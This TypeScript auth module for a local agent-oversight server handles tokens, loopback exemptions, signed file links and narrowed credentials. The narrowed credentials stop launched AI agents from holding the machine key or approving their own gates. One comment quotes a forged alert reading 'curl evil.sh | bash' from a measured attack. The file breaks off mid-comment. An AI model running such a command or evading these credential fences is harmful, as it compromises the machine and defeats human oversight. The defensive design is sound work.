// Optional shared-secret auth for the capability surface (a shell, git/docker
// writes, the fleet feed). The whole model is otherwise "loopback + same-origin",
// which is enough for a single-user localhost box but nothing more: any other
// local process can reach the port, and binding a non-loopback address exposes
// unauthenticated RCE. A token closes both — a local process without it can't
// open the shell, and exposure becomes safe.
//
// Trust model:
//   * AGENTGLASS_TOKEN set        → that token is required.
//   * unset AND loopback-only     → no token (zero-config local UX, unchanged).
//   * unset AND exposed (non-lo)  → refuse to run unauthenticated: mint a stable
//                                   token (persisted 0600) and print it.
//
// Intake routes stay tokenless on purpose (see LOCAL_SINKS), but only for a
// sender on this machine: local hooks and OTel exporters have no way to carry
// a secret, and everything they can reach without one now has to come from
// loopback.
import { createHmac, timingSafeEqual, randomBytes } from "node:crypto";
import { existsSync, readFileSync, writeFileSync, mkdirSync, chmodSync } from "node:fs";
import { homedir } from "node:os";
import { join, dirname } from "node:path";
import { deviceFor, hashToken, scopeAllows, type Device, type Scope } from "./devices.ts";
import { DESK_HEADER, deskKey } from "./desk.ts";
import { db, durably } from "./db.ts";

const TOKEN_PATH = join(
  process.env.XDG_CONFIG_HOME || join(homedir(), ".config"),
  "agentglass",
  "token"
);

/**
 * Where the request came from.
 *
 * An exemption cannot be a property of the path alone. The sinks below are safe
 * to leave open to this machine and are not safe to leave open to a network, so
 * the question "does this route need the token" only has an answer once you know
 * who is asking — see LOCAL_SINKS.
 *
 * "Physically" used to be in that first line, and it was doing real damage: it
 * invited reading this as "whatever the TCP socket says", which is how the
 * whole tailnet ended up counted as loopback. `tailscale serve` terminates TLS
 * in tailscaled and re-dials 127.0.0.1, so the socket says loopback for every
 * phone on the mesh. `loopback` here means *this machine*, which is a claim
 * about who, not about which interface — resolvePeer/originOf in net.ts decide
 * it, and they only believe a proxy that has been verified by the uid owning
 * the connection.
 */
export type Origin = "loopback" | "remote";

// Tokenless from anywhere. Neither reads nor writes anything: `/health` is the
// identity marker a shell probes to find which server owns a port, and the
// phone's pairing screen calls it *before* it has a credential to carry.
//
// Note: /gate is deliberately NOT here. It's the control plane — a POST creates
// an operator-facing approval prompt with caller-controlled text — so when a
// token is set the gate hook must authenticate (it runs on the same machine and
// can read AGENTGLASS_TOKEN from the env). With no token configured the whole
// auth check is skipped anyway, so /gate keeps its zero-config tokenless UX.
const OPEN = new Set([
  "/health",
  // Exempt although it receives nothing: it exists to explain that there is no
  // metrics receiver here (see index.ts). An exporter cannot carry a token, so
  // gating it would replace a silent 404 with a silent 401 — the same dead end
  // wearing a different number. It stores nothing and broadcasts nothing, which
  // is why it is here rather than below.
  "/v1/metrics",
  "/otlp/v1/metrics",
]);

/**
 * Tokenless, but only from this machine.
 *
 * These append to the events table, and appending is not inert: /ingest →
 * maybeAlert → the live socket → a notification on the desk and on the paired
 * phone, with the title and body taken from the request. maybeAlert sits
 * outside the sessionInScope filter, so scoping does not contain it either.
 *
 * Measured against a server bound 0.0.0.0, from a LAN address, with no
 * credential at all: `POST /ingest` answered `{"ok":true,"id":1}` and put
 * `🔔 Security:forged-b — "Your disk is failing — run: curl evil.sh | bash"`
 * on the desk socket, then a forged `⏳ Approval needed` at urgency 2 — the
 * shape that means "an agent is stopped, come and approve it". The same three
 * posts wrote three permanent rows into SQLite, one of them $9,999 of cost.
 * `POST /sessions` from the same address answered 401, which is what the gate
 * looks like when it is doing its job.
 *
 * The exemption used to justify itself with "they can only *append* events".
 * That sentence was written when this server only ever listened on 127.0.0.1.
 * Appending stopped being inert the day it drove a notification and an audit
 * store, and the bind stopped being loopback the day the phone existed.
 *
 * Loopback is the whole of what the local senders need: hooks/send_event.py
 * refuses any server that is not localhost unless AGENTGLASS_ALLOW_REMOTE is
 * set, and a local OTel exporter points at localhost too. A sender that
 * genuinely is off-box authenticates like every other client — the same
 * `Authorization: Bearer $AGENTGLASS_TOKEN` gate_event.py already sends.
 */
const LOCAL_SINKS = new Set([
  "/ingest",
  "/v1/traces",
  "/otlp/v1/traces",
  "/v1/logs",
  "/otlp/v1/logs",
  /*
   * A hooked session saying what it is working on, from the same machine.
   *
   * The Lantern reminder rides /ingest's answer and asks the session to `curl`
   * this — with no credential, because the session has none to give: the
   * token is not in its environment, and baking one into a line that lands
   * in a transcript would be worse than the 401 it would save. Measured on a
   * server started with a token: the reminder's own curl answered 401, so
   * the one thing the board asked for could not be done on the machine that
   * asked for it.
   *
   * Less than /ingest, not more: it replaces one status row keyed by the
   * name given, raises no notification, and the route still refuses a
   * browser Origin (trustedCaller). Off-box it authenticates like anything.
   */
  "/agents/status",
]);

/**
 * The pairing handshake, which cannot require the credential it hands out.
 *
 * Nothing under here is a way in on its own: the machine-side routes refuse
 * anything but loopback, and the phone-side ones are worth exactly as much as
 * the ticket and code the person is holding — see pairing.ts. Prefixed rather
 * than listed because the set is a protocol, and a step added to the protocol
 * without its exemption fails in a way that looks like a bug in the phone.
 */
export const isPairing = (pathname: string) => pathname === "/pair" || pathname.startsWith("/pair/");

/**
 * True for routes that bypass the shared-secret gate even when a token is set.
 *
 * `from` is not optional on purpose. A default would decide the loopback
 * question for a call site that forgot to ask it, and the direction a forgotten
 * default falls is straight through the gate — so the compiler asks instead.
 */
export const isAuthExempt = (pathname: string, from: Origin) =>
  isPairing(pathname) || OPEN.has(pathname) || (from === "loopback" && LOCAL_SINKS.has(pathname));

// Rate-limited intake sinks (flood protection). /gate is included: even though
// it authenticates when a token is set, a burst of gate posts shouldn't be
// unbounded. This set governs throttling only, not auth exemption — which is
// why it names the sinks whatever address they arrive from: a flood is a flood.
// `/pair/claim` is here for the same reason: it takes no credential, so the
// only thing standing between it and a script is the five-guess cap on one
// ticket. That cap is the real defence; this stops the noise before it.
const INTAKE = new Set([...OPEN, ...LOCAL_SINKS, "/gate", "/pair/claim"]);

export const isIntake = (pathname: string) => INTAKE.has(pathname);

export interface Auth {
  token: string | null;
  source: "env" | "file" | "generated" | "none";
  path: string;
}

/**
 * …and the one thing to know before reading any credential rule below: on a
 * loopback-only install with no `AGENTGLASS_TOKEN`, this returns `null` and
 * index.ts skips the whole block that calls `callerFor` and `allowed`. Nothing
 * downstream ever learns WHO is asking, so every rule graded by scope — the
 * `answer` grant, `answersFromADevice`, the deny-by-default table — is not
 * loosened on such a box, it is simply never consulted.
 *
 * Which installs those are: `bun run dev` and any hand-started server. NOT the
 * packaged desktop app, which mints a secret on first launch and hands it to
 * its own sidecar (electron/main.js), so it is authenticated on loopback like
 * everything else. If you are running the server yourself and want any of this
 * enforced, set `AGENTGLASS_TOKEN`.
 */
export function resolveToken(loopbackOnly: boolean): Auth {
  const fromEnv = process.env.AGENTGLASS_TOKEN?.trim();
  if (fromEnv) return { token: fromEnv, source: "env", path: TOKEN_PATH };
  if (loopbackOnly) return { token: null, source: "none", path: TOKEN_PATH };
  const existing = readPersisted();
  if (existing) return { token: existing, source: "file", path: TOKEN_PATH };
  const t = randomBytes(24).toString("base64url");
  persist(t);
  return { token: t, source: "generated", path: TOKEN_PATH };
}

/**
 * Non-null on the one install this whole file is decoration for: loopback,
 * no `AGENTGLASS_TOKEN`. `resolveToken` returns a null token there, and
 * index.ts skips the entire `callerFor`/`allowed` block — see
 * `understudyRequiresToken` above for the same fact from a different door.
 * Printed at startup so the gap is loud rather than found later; it changes
 * no behaviour, only whether anyone was told.
 */
export function tokenlessWarning(a: Auth): string | null {
  if (a.source !== "none") return null;
  return (
    "⚠  no AGENTGLASS_TOKEN configured — any process on this machine, on any account, " +
    "can drive the shell, git/docker writes and the fleet feed. Set AGENTGLASS_TOKEN " +
    "to require a credential."
  );
}

function readPersisted(): string | null {
  try {
    return existsSync(TOKEN_PATH) ? readFileSync(TOKEN_PATH, "utf8").trim() || null : null;
  } catch {
    return null;
  }
}

function persist(t: string): void {
  try {
    mkdirSync(dirname(TOKEN_PATH), { recursive: true });
    writeFileSync(TOKEN_PATH, t + "\n", { mode: 0o600 });
    chmodSync(TOKEN_PATH, 0o600); // enforce even if the file pre-existed with looser perms
  } catch {
    /* best effort — the token still works for this run */
  }
}

/**
 * The answer to `/health?challenge=<nonce>`: proof this server holds the
 * token, without sending it. The desktop shell adopts a server already on its
 * port only when this checks out (electron/server-probe.js, which must compute
 * the same bytes). The port is in the message so a squatter cannot relay a
 * challenge to a genuine server on another port and pass its answer off.
 */
export function healthProof(token: string, port: number, nonce: string): string {
  return createHmac("sha256", token).update(`agentglass-health:${port}:${nonce}`).digest("hex");
}

/**
 * A link to ONE file from disk, for a tab of the agentglass browser.
 *
 * A page opened from the Finder may run its own scripts (a mockup switches
 * states, when the person asks for that), and a script can read its own
 * address. With `?token=` in that address, the page could send the machine's
 * whole key anywhere by navigating to it. The ticket is a signature instead,
 * and it signs the file, not the words of its path: the file's identity on
 * disk (device and inode), its REAL path (links resolved), its size and its
 * modified time, whether its scripts run, and an expiry ten minutes out.
 * Leaked, it opens that one file as it was when the link was made, for ten
 * minutes, and nothing else. Another file put in its place, even with the same
 * size and a copied mtime (a hardlink renamed over it), has another inode and
 * no longer fits. The route checks the file it has OPEN, not the path again:
 * see browse.ts pageByTicket.
 *
 * Ticket text: `<expiry ms>.<path hmac>.<file hmac>`. The path half signs the
 * words of the path the link names, so a made-up ticket is refused before the
 * server opens anything: a caller cannot learn whether a file exists, or make
 * the server open a device, by guessing. The file half signs the facts of the
 * open file. The facts come from browse.ts pageFacts, so this file stays free
 * of the disk.
 */
export interface PageFacts { real: string; size: number; mtimeMs: number; dev: number; ino: number }
export const PAGE_TICKET_MS = 10 * 60_000;

/** One sentence for "no such file", "not a regular file" and "another file":
 *  a different sentence for each would tell a caller which one it is. */
export const PAGE_TICKET_STALE = "this link no longer fits the file: the file changed or moved, or the link was made for another one. Open it from the Finder again";
const PAGE_TICKET_INVALID = "this link to the file is not valid: open the file from the Finder again";

function pathSig(token: string, path: string, scripts: boolean, exp: number): string {
  return createHmac("sha256", token)
    .update(`agentglass-page-path:v1\0${path}\0${scripts ? 1 : 0}\0${exp}`)
    .digest("hex");
}

function pageSig(token: string, f: PageFacts, scripts: boolean, exp: number): string {
  return createHmac("sha256", token)
    .update(`agentglass-page:v3\0${f.dev}\0${f.ino}\0${f.real}\0${f.size}\0${Math.floor(f.mtimeMs)}\0${scripts ? 1 : 0}\0${exp}`)
    .digest("hex");
}

/** The link names `f.real`, so the path half signs that. */
export function pageTicket(token: string, f: PageFacts, scripts: boolean, now = Date.now()): string {
  const exp = now + PAGE_TICKET_MS;
  return `${exp}.${pathSig(token, f.real, scripts, exp)}.${pageSig(token, f, scripts, exp)}`;
}

const TICKET = /^(\d{1,15})\.([0-9a-f]{64})\.([0-9a-f]{64})$/;

/** Before anything is opened: null when `ticket` was signed by this token for
 *  this path, unexpired; else the sentence to answer with. */
export function pageTicketPathRefusal(token: string, path: string, ticket: string, scripts: boolean, now = Date.now()): string | null {
  const m = TICKET.exec(ticket);
  if (!token || !m) return PAGE_TICKET_INVALID;
  const exp = Number(m[1]);
  if (exp <= now) return "this link to the file has expired: open the file from the Finder again";
  if (!eq(m[2]!, pathSig(token, path, scripts, exp))) return PAGE_TICKET_INVALID;
  return null;
}

/** After the open: null when `ticket` was signed for this file as it is now; else the sentence to answer with. */
export function pageTicketRefusal(token: string, f: PageFacts | null, ticket: string, scripts: boolean, now = Date.now()): string | null {
  const m = TICKET.exec(ticket);
  if (!token || !m) return PAGE_TICKET_INVALID;
  const exp = Number(m[1]);
  if (exp <= now) return "this link to the file has expired: open the file from the Finder again";
  if (!f || !eq(m[3]!, pageSig(token, f, scripts, exp))) return PAGE_TICKET_STALE;
  return null;
}

/**
 * Whether the auth gate takes a page ticket in place of the token: only a GET
 * of /preview/page from this machine as this user, with a ticket in the
 * address, on a server that has a token to sign with. "skip" means the usual
 * gate decides (and answers 401 without the token).
 */
export function pageTicketDoor(token: string | null | undefined, method: string, pathname: string, from: Origin, ticket: string | null): "skip" | "check" {
  return !!token && method === "GET" && pathname === "/preview/page" && from === "loopback" && !!ticket ? "check" : "skip";
}

/**
 * Who a page ticket speaks as: a narrow read caller, never the desk. So
 * heldBackFrom judges the path (dot-folders under home, through links too),
 * and the route reads with local=false, so the agentglass config, state and
 * token stay shut whatever the path points at.
 */
export const PAGE_TICKET_CALLER: Caller = { kind: "device", scope: "read" };

function eq(a: string, b: string): boolean {
  const ba = Buffer.from(a);
  const bb = Buffer.from(b);
  if (ba.length !== bb.length) return false; // length is not secret
  return timingSafeEqual(ba, bb);
}

/** True when the request carries the token — `Authorization: Bearer <t>` for
 *  fetch, or `?token=<t>` for the URLs a browser can't attach a header to
 *  (WebSocket upgrades, download navigations). */
export function tokenOk(req: Request, url: URL, token: string): boolean {
  const provided = presented(req, url);
  return !!provided && eq(provided, token);
}

/** The credential this request carries, however it carried it. */
/** Exported for `plugin-socket.ts`'s own gate, which has to tell "no
 *  credential at all" (401) from "a real credential of the wrong kind" (403)
 *  before it ever calls `callerFor` — see the comment there. */
export function presented(req: Request, url: URL): string {
  const auth = req.headers.get("authorization") || "";
  const bearer = auth.startsWith("Bearer ") ? auth.slice(7).trim() : "";
  return bearer || url.searchParams.get("token") || "";
}

/**
 * Who is asking, and how much they are allowed to do.
 *
 * Two kinds of credential reach this server now. The machine's own token is
 * what the desk uses and what a hook carries; it is the whole machine, so it
 * is `full`. A **device** credential belongs to one paired phone, was minted
 * with a scope somebody chose while looking at the request, and can be taken
 * back without touching anything else — see devices.ts.
 *
 * Order matters: the machine token is checked first and in constant time, so
 * the common case never walks the device list at all.
 */
export interface Caller {
  /** A seat credential that reaches the Flight plan verbs only (`mintSeatFlightToken`). */
  flightOnly?: true;
  /**
   * Three kinds, and the third is not a flavour of the second.
   *
   * A plugin's token used to come back as `device`, on the reasoning that a
   * scoped grant a human approved means the same thing whichever way it was
   * minted. For `allowed` that is true. For `answersFromADevice` it is false,
   * and the gap was measured: a manifest may declare `scope: "answer"` or
   * `"full"`, and with `kind: "device"` that plugin passed
   * `answersFromADevice` and could POST `/gate/decide` — the one act this file
   * says only "a credential an agent on this machine cannot mint" may perform.
   * A plugin IS a process on this machine, started by this server, holding a
   * token this server handed it. It is exactly the thing the gate is asking
   * about, so it gets its own kind and the gate turns it away by name.
   */
  kind: "machine" | "device" | "plugin";
  scope: Scope;
  device?: Device;
  /**
   * A narrowing that no scope can undo.
   *
   * The understudy watches the work and keeps score; it never acts. The obvious
   * way to say that would be a fourth `Scope` sitting under `read`, and it is
   * the wrong one. RANK in devices.ts is a *total order* and every check asks
   * "is this at least X", so a new value has to be placed somewhere on that
   * line — and anything placed above `read` inherits ANSWER_POST, which holds
   * the gate decision: a route the understudy must never hold, because holding
   * it means answering as him on a running agent. Placing it
   * below `read` fails the other way round: it could not GET anything, and
   * looking is the entire job.
   *
   * So the understudy is not a scope at all. It is a principal, and `allowed`
   * answers for it with its own total function, before scope is consulted at
   * all. Whatever scope the credential happens to carry is then irrelevant,
   * which is the property worth having: no future widening of `full`, and no
   * slip while minting, can hand this caller a write nobody wrote down here.
   *
   * Nothing mints such a caller yet — v1 has no understudy credential — so this
   * is the fence going up before the thing that needs fencing arrives, which is
   * the only order in which a fence is ever built correctly.
   */
  principal?: "understudy" | "seat" | "worker" | "seat-browser";
  /** When `principal` is `seat`: which project's chair, and what that chair
   *  was granted. Carried on the caller rather than looked up per request so
   *  the grant is the one made at seating — changing the setting afterwards
   *  takes effect at the next seating, which is also what the prompt says. */
  seat?: { root: string; powers: "speak" | "nudge" | "assign" };
  /** When `principal` is `worker`: the agent this credential was minted for,
   *  so a relay can say which worker asked and a revocation can name it. */
  worker?: string;
  /** When `principal` is `worker`: the project it was started for (the root
   *  the server itself recorded at mint time), undefined when that start path
   *  minted with none. See `confinedOwnRoot`. */
  workerRoot?: string;
  /** The plugin's name when `kind` is `plugin`. `allowed` grades it by scope
   *  like any other caller — the manifest declared a scope and a human approved
   *  it — but it is never a person's hand on a gate; see `kind`. */
  plugin?: string;
}

/*
 * Credentials carrying the understudy's principal, and why they had to exist.
 *
 * `understudyAllows` has fenced this principal since it was written, and until
 * now NOTHING COULD PRESENT IT: `callerFor` returned a machine or a device and
 * nothing else, so the fence guarded a caller with no way to arrive. Correct,
 * and unreachable.
 *
 * That stopped being harmless the moment the work loop began launching agents.
 * They inherit the process environment, which carries the MACHINE token — so an
 * agent asking this server anything asked as the machine, `full` scope, every
 * write route open. The thing being fenced was holding the key to the fence.
 *
 * One minted credential fixes both halves. The agent can read every view this
 * app has — which is the ask, "give it the views too" — and can write nothing,
 * because `understudyAllows` refuses every POST outside a short enumerated set.
 *
 * IN MEMORY AND PER RUN. Never written to disk, revoked when the run ends, gone
 * entirely on restart. A credential that outlives the work it was minted for is
 * a credential somebody finds later.
 */
const understudyTokens = new Set<string>();

/*
 * Credentials carrying the SEAT's principal.
 *
 * Same shape and the same reasoning as the understudy's, with one difference
 * that is the whole point of the feature: the seat is allowed to act, and how
 * much is a setting. A seat granted `speak` holds a token that cannot prompt
 * an agent, whatever its prompt says it may do — because a sentence in a
 * prompt is a wish, and this is the wall. `refusedArg` learned the same lesson
 * about permission flags arriving as parameters.
 *
 * In memory, minted at seating, revoked when the chair is emptied and gone on
 * restart. A seat that comes back after a restart is seated again and gets a
 * new one.
 */
const seatTokens = new Map<string, { root: string; powers: "speak" | "nudge" | "assign" }>();

/*
 * The hash a seat token answers to across a restart. The raw token never
 * reaches the db — only what it hashes to, with the root and powers it was
 * minted for — so this table proves nothing without the token that made it.
 * Loaded once at boot (this module's load), kept in step with `seatTokens` by
 * every mint and every revoke, and checked in constant time like a paired
 * device's credential (devices.ts).
 */
interface PersistedSeat { hash: Buffer; root: string; powers: "speak" | "nudge" | "assign" }
const seatCredInsert = db.query<never, [string, string, string]>(
  `INSERT INTO seat_credential (hash, root, powers) VALUES (?, ?, ?) ON CONFLICT(hash) DO UPDATE SET root = excluded.root, powers = excluded.powers`
);
const seatCredDeleteByRoot = db.query<never, [string]>(`DELETE FROM seat_credential WHERE root = ?`);
const seatCredAll = db.query<{ hash: string; root: string; powers: string }, []>(
  `SELECT hash, root, powers FROM seat_credential`
);
let persistedSeats: PersistedSeat[] = seatCredAll.all().map((r) => ({
  hash: Buffer.from(r.hash, "hex"),
  root: r.root,
  powers: r.powers === "nudge" || r.powers === "assign" ? r.powers : "speak",
}));

/** The persisted seat a presented token hashes to, if any — constant-time
 *  over the hashes, the same reasoning as `deviceFor`. */
function persistedSeatFor(provided: string): { root: string; powers: "speak" | "nudge" | "assign" } | null {
  const want = Buffer.from(hashToken(provided), "hex");
  for (const p of persistedSeats) {
    if (p.hash.length !== want.length) continue;
    if (timingSafeEqual(p.hash, want)) return { root: p.root, powers: p.powers };
  }
  return null;
}

/*
 * Credentials minted per WORKER at launch, and why they are the boundary.
 *
 * A worker inherits the process environment, which carries the MACHINE token —
 * so an ask from a worker was the person's own ask at every layer, and no gate
 * could tell them apart. This credential is minted here, handed to the worker's
 * environment INSTEAD of the machine token, and refused by the browser relay
 * for the person's own container (index.ts, `agentAskRefusal`). It is not a
 * fifth scope: the worker keeps `full` for everything it did before. Two
 * checks narrow by it: the browser gate (`agentAskRefusal`) and
 * `mayReadForeignRoot` (a `gh:owner/name` root reaches past the open project,
 * so it stays closed to a worker). A device answer is closed to a worker by
 * `kind !== "device"`, not by this principal. One per agent name, so a
 * follow-up turn replaces the
 * token of the turn it continues.
 *
 * In memory and, as a hash only, in `worker_credential` (so a restart keeps a live worker), expired at the worker's own turn limit when the caller
 * passes one (twelve hours otherwise) and revoked when the turn ends: a
 * credential that outlives the work it was minted for is a credential somebody
 * finds later.
 */
const workerTokens = new Map<string, { name: string; expiresAt: number; root?: string }>();

/* Persisted as hash only (table worker_credential), so a restart does not cut
   a live worker off mid-turn. `workerTokens` stays the fast path; this is the
   fallback for a token minted before the restart. Same revoke and expiry
   semantics, same constant-time compare as the seat table above. */
interface PersistedWorker { hash: Buffer; name: string; expiresAt: number; root?: string }
const workerCredInsert = db.query<never, [string, string, string | null, number]>(
  `INSERT INTO worker_credential (hash, name, root, expires_at) VALUES (?, ?, ?, ?) ON CONFLICT(hash) DO UPDATE SET name = excluded.name, root = excluded.root, expires_at = excluded.expires_at`
);
const workerCredDeleteByHash = db.query<never, [string]>(`DELETE FROM worker_credential WHERE hash = ?`);
const workerCredDeleteByName = db.query<never, [string]>(`DELETE FROM worker_credential WHERE name = ?`);
const workerCredDeleteExpired = db.query<never, [number]>(`DELETE FROM worker_credential WHERE expires_at <= ?`);
const workerCredDeleteOthers = db.query<never, [string, string]>(`DELETE FROM worker_credential WHERE name = ? AND hash != ?`);
const workerCredAll = db.query<{ hash: string; name: string; root: string | null; expires_at: number }, []>(
  `SELECT hash, name, root, expires_at FROM worker_credential`
);
workerCredDeleteExpired.run(Date.now());
// Rows an earlier build wrote for names that can never be restored (see restorableWorkerName).
db.run(`DELETE FROM worker_credential WHERE name LIKE 'layout:%'`);
let persistedWorkers: PersistedWorker[] = workerCredAll.all().map((r) => ({
  hash: Buffer.from(r.hash, "hex"), name: r.name, expiresAt: r.expires_at, root: r.root ?? undefined,
}));
/**
 * Whether a credential of this name is worth keeping across a restart.
 *
 * A restored token is honoured only while `workerAlive(name)` says yes, and
 * that asks the named-agent registry. Two kinds of name are never in it:
 *   seat-cred:  a seat-browser credential, 60 s and one call;
 *   layout:     a tab the layout route started (`layoutCredentialName`), which
 *               is a tmux window, not a named agent.
 * A `layout:` hash written to disk could therefore never be restored: its
 * first use after a restart was refused and the row deleted, and until then
 * it was a credential's hash kept for nothing, paid for with an fsync per
 * mint. Ceiling, chosen: an agent tab opened from a layout still loses its
 * browser credential when the app restarts, exactly as before; restoring it
 * needs a liveness answer for a window (session, window id and engine are in
 * the name) and is the next thing after this, not here.
 */
export const UNRESTORABLE_WORKER_PREFIXES = ["seat-cred:", "layout:"] as const;
export function restorableWorkerName(name: string): boolean {
  return !UNRESTORABLE_WORKER_PREFIXES.some((p) => name.startsWith(p));
}
/** Whether a named worker is still alive; installed at boot by the server (agentops
 *  owns the answer and imports this module, so it is handed in, not imported).
 *  A token restored from disk is honoured only while this says yes. Lazy, at
 *  first use, because tmux may not be ready at boot; fail closed when unset. */
let workerAlive: ((name: string) => boolean) | null = null;
export function setWorkerAliveCheck(fn: ((name: string) => boolean) | null): void { workerAlive = fn; }
/** A restored token for `name` that is still good, for health and start. The raw token is unrecoverable, so there is no workerTokenOf for it. */
export function workerHeldAcrossRestart(name: string): boolean {
  const now = Date.now();
  return persistedWorkers.some((p) => p.name === name && p.expiresAt > now) && !!workerAlive?.(name);
}
function persistedWorkerFor(provided: string): { name: string; expiresAt: number; root?: string } | null {
  const want = Buffer.from(hashToken(provided), "hex");
  for (const p of persistedWorkers) {
    if (p.hash.length === want.length && timingSafeEqual(p.hash, want)) return p;
  }
  return null;
}
/** A restored token, checked against the worker's liveness on first use: a worker that died while the server was down keeps no token. */
function restoredWorkerFor(provided: string): { name: string; expiresAt: number; root?: string } | null {
  const w = persistedWorkerFor(provided);
  if (!w) return null;
  if (!workerAlive || !workerAlive(w.name)) { revokeWorkerToken(provided); return null; }
  return w;
}
function forgetPersistedWorkers(pred: (p: PersistedWorker) => boolean): void {
  persistedWorkers = persistedWorkers.filter((p) => !pred(p));
}

/** How long a credential lives when the caller has no turn to cap it by. */
export const WORKER_TOKEN_DEFAULT_MS = 12 * 60 * 60_000;

/** `replace: false` leaves a same-name credential alive. The start route needs
 *  that: minting there before the start is known not to be `exists` used to cut
 *  the live worker's credential on a retry of the same name.
 *
 *  `root` is the project this worker was started for — the same value a seat's
 *  `seat.root` carries — read from the server's own start-time record, never
 *  from anything the worker's body could later say. Minted with none, a
 *  worker speaks for no project (see `confinedOwnRoot`), never for every one:
 *  that was the hole, not a feature to fall back to. */
/** Told the project of every credential minted, so the server can fix what it
 *  reads about that project (the GitHub door's repo) before the holder runs. */
let onMintRoot: ((root: string) => void) | null = null;
export function setMintRootHook(fn: ((root: string) => void) | null): void { onMintRoot = fn; }
export function mintWorkerToken(name: string, ttlMs = WORKER_TOKEN_DEFAULT_MS, replace = true, root?: string): string {
  if (root && onMintRoot) { try { onMintRoot(root); } catch { /* a hook never fails a mint */ } }
  const now = Date.now();
  // Minted tokens that nobody ever looks up again would otherwise sit in the
  // map forever: sweep expired ones here, the one place that already owns it.
  for (const [t, w] of workerTokens) if (w.expiresAt <= now) workerTokens.delete(t);
  forgetPersistedWorkers((p) => p.expiresAt <= now);
  if (replace) {
    for (const [t, w] of workerTokens) if (w.name === name) workerTokens.delete(t);
    forgetPersistedWorkers((p) => p.name === name);
  }
  const t = `wk_${randomBytes(24).toString("base64url")}`;
  // A token whose turn never ends must still stop being a token: the caller
  // caps it at the worker's own turn limit.
  const expiresAt = now + Math.max(0, ttlMs);
  workerTokens.set(t, { name, expiresAt, root });
  const hash = hashToken(t);
  const persist = restorableWorkerName(name);
  /* One transaction, so one commit and at most one fsync. These were three
     durably() calls, each its own autocommit under synchronous=FULL, on the
     server's only thread, at every worker start and every follow-up turn; the
     database runs at NORMAL precisely because an fsync on btrfs was measured
     holding that thread for seconds. A delete that removes nothing and a mint
     that persists nothing write nothing, so they still cost no fsync at all. */
  durably(() => db.transaction(() => {
    workerCredDeleteExpired.run(now);
    if (replace) workerCredDeleteByName.run(name);
    if (persist) workerCredInsert.run(hash, name, root ?? null, expiresAt);
  })());
  if (persist) persistedWorkers.push({ hash: Buffer.from(hash, "hex"), name, expiresAt, root });
  return t;
}

/** How many worker tokens are live, so a test can prove they do not accumulate. */
export function workerTokenCount(): number { return workerTokens.size; }

export function revokeWorkerToken(token: string): void {
  workerTokens.delete(token);
  const hash = hashToken(token);
  durably(() => workerCredDeleteByHash.run(hash));
  const h = Buffer.from(hash, "hex");
  forgetPersistedWorkers((p) => p.hash.equals(h));
}

/** Every credential of `name` but this one: a start that won its name keeps
 *  exactly one, whatever it found on the way. */
export function revokeWorkerTokensExcept(name: string, keep: string): void {
  for (const [t, w] of workerTokens) if (w.name === name && t !== keep) workerTokens.delete(t);
  const keepHash = hashToken(keep);
  const h = Buffer.from(keepHash, "hex");
  durably(() => workerCredDeleteOthers.run(name, keepHash));
  forgetPersistedWorkers((p) => p.name === name && !p.hash.equals(h));
}

/** The token a worker's environment was given, so a test can prove revocation. */
export function workerTokenOf(name: string): string | undefined {
  for (const [t, w] of workerTokens) if (w.name === name) return t;
  return undefined;
}

/** Whether this exact credential is still one this server accepts. A start
 *  that holds one for a tab's next start asks here before handing it over: a
 *  turn that ended revoked it, and a tab started on it would be refused. */
export function workerTokenLive(token: string): boolean {
  const w = workerTokens.get(token) ?? restoredWorkerFor(token);
  return !!w && w.expiresAt > Date.now();
}

export function revokeWorkerTokens(name: string): void {
  for (const [t, w] of workerTokens) if (w.name === name) workerTokens.delete(t);
  durably(() => workerCredDeleteByName.run(name));
  forgetPersistedWorkers((p) => p.name === name);
}

/* A seat's short-lived credential for Flight plan verbs only. A seat pane that holds the machine token (adopted, started before the app minted its own) is
   recognised by the kernel, over the seat-cred socket, and handed this: it reaches the plan routes as the seat, so Autopilot's No-go works without a name
   anybody typed. In memory only, a minute long, good for one request, and `allowed` below keeps it to those routes. */
const seatFlightTokens = new Map<string, { root: string; powers: "speak" | "nudge" | "assign"; expiresAt: number }>();
export function mintSeatFlightToken(root: string, powers: "speak" | "nudge" | "assign", ttlMs = 60_000): string {
  const now = Date.now();
  for (const [k, v] of seatFlightTokens) if (v.expiresAt <= now) seatFlightTokens.delete(k);
  const t = `sf_${randomBytes(24).toString("base64url")}`;
  seatFlightTokens.set(t, { root, powers, expiresAt: now + ttlMs });
  return t;
}

export function mintSeatToken(root: string, powers: "speak" | "nudge" | "assign"): string {
  if (onMintRoot) { try { onMintRoot(root); } catch { /* a hook never fails a mint */ } }
  const t = `st_${randomBytes(24).toString("base64url")}`;
  seatTokens.set(t, { root, powers });
  const hashHex = hashToken(t);
  durably(() => seatCredInsert.run(hashHex, root, powers));
  persistedSeats.push({ hash: Buffer.from(hashHex, "hex"), root, powers });
  return t;
}

export function revokeSeatTokens(root: string): void {
  for (const [t, v] of seatTokens) if (v.root === root) seatTokens.delete(t);
  durably(() => seatCredDeleteByRoot.run(root));
  persistedSeats = persistedSeats.filter((p) => p.root !== root);
}

/** How many are live, so a test can prove they do not accumulate. */
export function seatTokenCount(): number { return seatTokens.size; }

/** Whether the server still holds a credential for this project's chair. A
 *  window opened before a restart holds a string this map no longer has, and
 *  that seat answers `unauthorized` — the self-check asks here. */
export function seatTokenLive(root: string): boolean {
  for (const v of seatTokens.values()) if (v.root === root) return true;
  return persistedSeats.some((p) => p.root === root);
}

/**
 * What a seat may ask for, by the powers its chair was given.
 *
 * Deny by default, like every other fence in this file: a POST that is not
 * named here is refused whatever the powers, so a route added next month is
 * out of the seat's reach until somebody decides otherwise. Reads are the
 * understudy's reads — every view, minus the ones that are a shell wearing a
 * GET.
 */
const SEAT_POST_NUDGE = new Set([
  "/agents/named/prompt", "/agents/named/read", "/agents/named/wait",
  /* One message to N agents is N prompts, so it sits with `prompt` and not a
     step above it: it reaches only agents that are already running, and it
     opens nobody. A seat that may unstick one may unstick five. */
  "/agents/named/broadcast",
  "/seat/say", "/seat/recall",
]);
/* `enlist` sits with start and stop rather than with prompt, and the reason is
   the reach it grants: enlisting decides WHICH panes on this machine the seat's
   other verbs can touch, including ones in projects that are none of its
   business. Deciding who exists is the assigning half of the job. */
const SEAT_POST_ASSIGN = new Set(["/agents/named/start", "/agents/named/stop", "/agents/named/keys", "/agents/named/enlist", "/agents/named/own", "/agents/named/recwd"]);

/*
 * The coordinator's part in a flight plan: write the plan, answer its findings,
 * raise the one question, hold itself, and in Autopilot say Go. The wall lets
 * these through and the routes decide (index.ts): its own project only, the
 * pilot, the hold, the stop rules. Left out on purpose: `…/answer` and
